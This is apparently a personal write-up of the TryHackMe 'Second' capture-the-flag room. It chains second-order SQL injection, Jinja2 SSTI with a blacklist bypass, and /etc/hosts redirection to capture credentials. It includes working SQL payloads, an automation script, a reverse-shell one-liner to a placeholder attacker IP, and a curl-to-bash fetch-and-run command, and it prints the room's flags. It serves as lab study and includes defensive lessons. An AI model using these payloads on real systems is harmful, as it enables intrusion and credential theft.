---
tags:
  - CTF
  - TryHackMe
  - writeup
  - acl
  - hosts-hijack
  - jinja2
  - linux
  - second-order-sqli
  - ssh-tunnel
  - ssti
  - waf-bypass
  - werkzeug
  - web
  - linux-privesc
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{WaF_wAf_2nd_0rd3r_SQl_1nJ3ct1on}
  user: THM{WaF_wAf_2nd_0rd3r_SQl_1nJ3ct1on}
  root: THM{M1nd_Y0uR_AcC3s$_C0nTr0l}
---

# Second — TryHackMe

## Summary
A Python Werkzeug web app with a Word Counter feature. Username is stored in the DB then reflected in the app — enabling second-order SQL injection that bypasses WAF. Initial foothold via SSH leads to a second internal Flask app with second-order SSTI. Privilege escalation via ACL write access to `/etc/hosts` — redirecting an automated login script to a controlled server to capture root credentials in plaintext.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `THM{WaF_wAf_2nd_0rd3r_SQl_1nJ3ct1on}` |
| Root flag | `THM{M1nd_Y0uR_AcC3s$_C0nTr0l}` |

---

## Enumeration
```bash
nmap -sVC -p- --min-rate 10000 <IP>
# 22/SSH, 8000/HTTP (Werkzeug Python server)

# Web app at http://<IP>:8000/
# Register/login functionality → Word Counter page
# Username reflected back on dashboard after login
```

---

## Step 1 — Second-Order SQL Injection

### Why "second order"
The WAF blocks SQL injection at the **registration** input point. But the payload is stored in the DB as-is, then retrieved and dropped unsanitized into a SQL query when the Word Counter feature runs. The injection fires on the **second** database interaction, not the first.

> [!note] Second-Order Injection Bypass
> The WAF only inspects registration input. The payload survives storage and fires when retrieved for a different query. This bypasses any input-side filtering since the injection happens at query time, not submission time.

### Column count discovery

Register with username: `' union select 1,2,3,4-- -`

Log in, submit text to Word Counter. If page loads without 500 error, column count is correct. The number `2` appears as the "username" — confirming 4 columns with column 2 reflected.

### Data extraction payloads

```
# Enumerate databases
' union select 1,(select group_concat(SCHEMA_NAME,"\r\n") from Information_Schema.SCHEMATA),3,4-- -

# Enumerate tables and columns
' union select 1,(select group_concat(TABLE_NAME,":",COLUMN_NAME,"\r\n") from Information_Schema.COLUMNS where TABLE_SCHEMA = 'website'),3,4-- -

# Dump credentials
' union select 1,(select group_concat(username,":",password,"\r\n") from website.users),3,4-- -
```

### Script to automate (register → login → submit)

```python
import requests, re

base = "http://<IP>:8000"
s = requests.Session()

payload = "' union select 1,(select group_concat(username,':',password,'\r\n') from website.users),3,4-- -"

# Register with payload as username
s.post(f"{base}/register", data={"username": payload, "password": "test"})

# Login
s.post(f"{base}/login", data={"username": payload, "password": "test"})

# Trigger word counter (fires the second-order query)
r = s.post(f"{base}/wordcounter", data={"text": "hello world"})

# Extract reflected output
match = re.search(r'<p id=results>(.*?)</p>', r.text, re.DOTALL)
if match:
    print(match.group(1))
```

Recovered credentials for user `smokey` — SSH works.

```bash
ssh smokey@<IP>
cat ~/user.txt
# THM{WaF_wAf_2nd_0rd3r_SQl_1nJ3ct1on}
```

---

## Step 2 — Internal Flask App + Second-Order SSTI

```bash
# As smokey — enumerate
ls /opt/
# Second Flask project running on localhost:5000

cat /opt/<project>/app.py
# /login route uses render_template_string(username) — no sanitization
# /register route uses render_template properly — WAF blacklist present on /login

# SSH tunnel to reach localhost:5000
ssh -L 5000:127.0.0.1:5000 smokey@<IP>
# Now browse http://127.0.0.1:5000/
```

### SSTI confirmation

Register with username `{{7*7}}` → login → page shows `49`. Confirmed Jinja2 SSTI.

### WAF bypass for RCE

Standard SSTI payloads (referencing `__class__`, `__init__`, `__globals__`, `__builtins__`) are blacklisted. Use attribute access bypass:

> [!tip] Jinja2 WAF Bypass via |attr()
> When dunder attributes are blacklisted as strings, use `|attr()` with hex-encoded names (`\x5f\x5f`). Jinja2's filter pipeline is flexible enough to bypass any string-matching denylist.

```python
# Blacklist bypass — use |attr() filter instead of dot notation
{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('id')|attr('read')()}}
```

### Reverse shell via SSTI

```bash
# On Kali — create shell.sh
echo 'bash -i >& /dev/tcp/<YOUR_IP>/4444 0>&1' > /tmp/shell.sh

# Serve it
python3 -m http.server 80

nc -lvnp 4444
```

Register username with payload to fetch and execute `shell.sh`:
```
{{request|attr(...)popen('curl http://<YOUR_IP>/shell.sh|bash')...}}
```

Shell lands as `hazel`.

---

## Step 3 — /etc/hosts ACL Abuse → Root Credential Capture

> [!warning] Extended ACLs Are Invisible to ls -la
> Standard `ls -la` will not show that `hazel` has write access to `/etc/hosts`. Always run `getfacl` on critical files during post-exploitation — extended ACLs are a common blind spot.

```bash
# As hazel — check ACLs
getfacl -a /etc/hosts
# hazel has WRITE access to /etc/hosts (misconfigured ACL)

# Check Apache config for internal PHP site
cat /etc/apache2/sites-available/*.conf
# dev_site.thm → localhost:8080

# Current hosts entry
cat /etc/hosts
# 127.0.0.1 dev_site.thm

# Check cronjobs with pspy
./pspy64
# Python script runs every minute as smokey — logs into dev_site.thm:8080
```

### Redirect dev_site.thm to attacker

```bash
# Edit /etc/hosts to point dev_site.thm at your Kali IP
echo "<YOUR_IP> dev_site.thm" >> /etc/hosts
# (or replace existing entry)

# On Kali — host a fake login page on port 8080
# Copy index.php from the real site or use nc listener

nc -lvnp 8080
# Wait up to 1 minute for the cron to fire

# Capture the POST request — contains smokey's credentials URL-encoded
# URL-decode the password field
python3 -c "import urllib.parse; print(urllib.parse.unquote('<encoded_password>'))"
```

The captured password is reused for root.

> [!important] Password Reuse
> The captured credential from the automated login script is reused as the root password. Always test captured creds against `su -` and SSH before looking for more complex privesc paths.

```bash
su - root
# Password: <captured_password>
cat /root/root.txt
# THM{M1nd_Y0uR_AcC3s$_C0nTr0l}
```

---

## Attack Chain Summary

```
Port 8000 Werkzeug app
  → Register with UNION payload → WAF bypassed (stored in DB)
  → Login + word counter triggers second-order SQLi
  → Dump website.users → smokey credentials
  → SSH as smokey → user flag

  → /opt internal Flask app on localhost:5000
  → SSH tunnel → access app
  → Register {{7*7}} → SSTI confirmed (Jinja2)
  → WAF blacklist bypass via |attr() → RCE → reverse shell as hazel

  → getfacl /etc/hosts → hazel has write access
  → pspy → smokey logs into dev_site.thm every minute via cron
  → Edit /etc/hosts → redirect dev_site.thm to attacker IP
  → nc listener on 8080 → capture POST with smokey's password
  → su root with captured password → root flag
```

---

## Key Concepts

**Second-Order SQL Injection**
Input is sanitized or filtered at the point of entry (registration) but stored raw in the database. When that value is later retrieved and used in a new SQL query without sanitization, the payload executes. The WAF never sees it — the attack fires on the second query, not the first. Classic in apps that sanitize input but not output-to-query flows.

**Second-Order SSTI**
Same concept applied to templates. Username stored with `{{payload}}` is later passed to `render_template_string()` which evaluates it. The template engine processes it on retrieval, not on storage.

**Jinja2 SSTI WAF bypass via `|attr()`**
When `__class__`, `__init__`, etc. are blacklisted as strings, the `|attr()` filter accesses attributes by name — and those names can be hex-encoded, concatenated, or passed indirectly to bypass string matching. Jinja2's filter pipeline is Turing-complete; a blacklist is never a reliable defense.

**Linux ACLs (Access Control Lists)**
Standard Unix permissions (owner/group/other) are only part of the story. `getfacl` reveals extended ACL entries that grant additional users read/write/execute on files regardless of standard permissions. `hazel` having write on `/etc/hosts` was invisible to `ls -la` — only `getfacl` exposed it.

**Credential capture via hosts redirect**
When a cron job or automation script connects to a hostname, editing `/etc/hosts` redirects that connection to a controlled server. If the script submits credentials (e.g., a login POST), those credentials are captured in plaintext. No MITM tooling required — just a listener and a modified hosts entry.

---

## Tools

| Tool | Purpose |
|---|---|
| `requests` (Python) | Automate register → login → word counter cycle |
| `ssh -L` | Local port forwarding to reach localhost:5000 |
| `pspy` | Monitor cron jobs and running processes without root |
| `getfacl` | Reveal extended ACL permissions invisible to `ls` |
| `nc` | Capture incoming POST from automated login script |

---

## Lessons Learned

1. **WAF at input ≠ WAF at query time.** Second-order injection is specifically designed to exploit this gap. Any value that is stored and later used in a query needs sanitization at the query stage, not just at input. Parameterized queries eliminate this entirely.

2. **Template engine blacklists are not security.** Jinja2's attribute access model is too flexible for a denylist to close. `render_template_string()` with user-controlled input is the root cause — no amount of filtering makes it safe.

3. **`getfacl` should be standard post-exploitation.** Extended ACLs are invisible to standard `ls -la`. `/etc/hosts` write access as a non-root user is an unusual but real privilege that enables the entire privesc chain here.

4. **Automation scripts are credential exposure risks.** Any script that logs into a service, especially via HTTP POST, is a liability if `/etc/hosts` or DNS can be influenced. Credentials should use certificate-based auth or be validated against a pinned IP, not a hostname.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `netcat` | Reverse shell listener / networking |
| `curl` | HTTP requests / API interaction |
| `ssh` | Remote shell access |
| `pspy` | Process monitoring without root |

---

*TryHackMe — Second | Pwned*
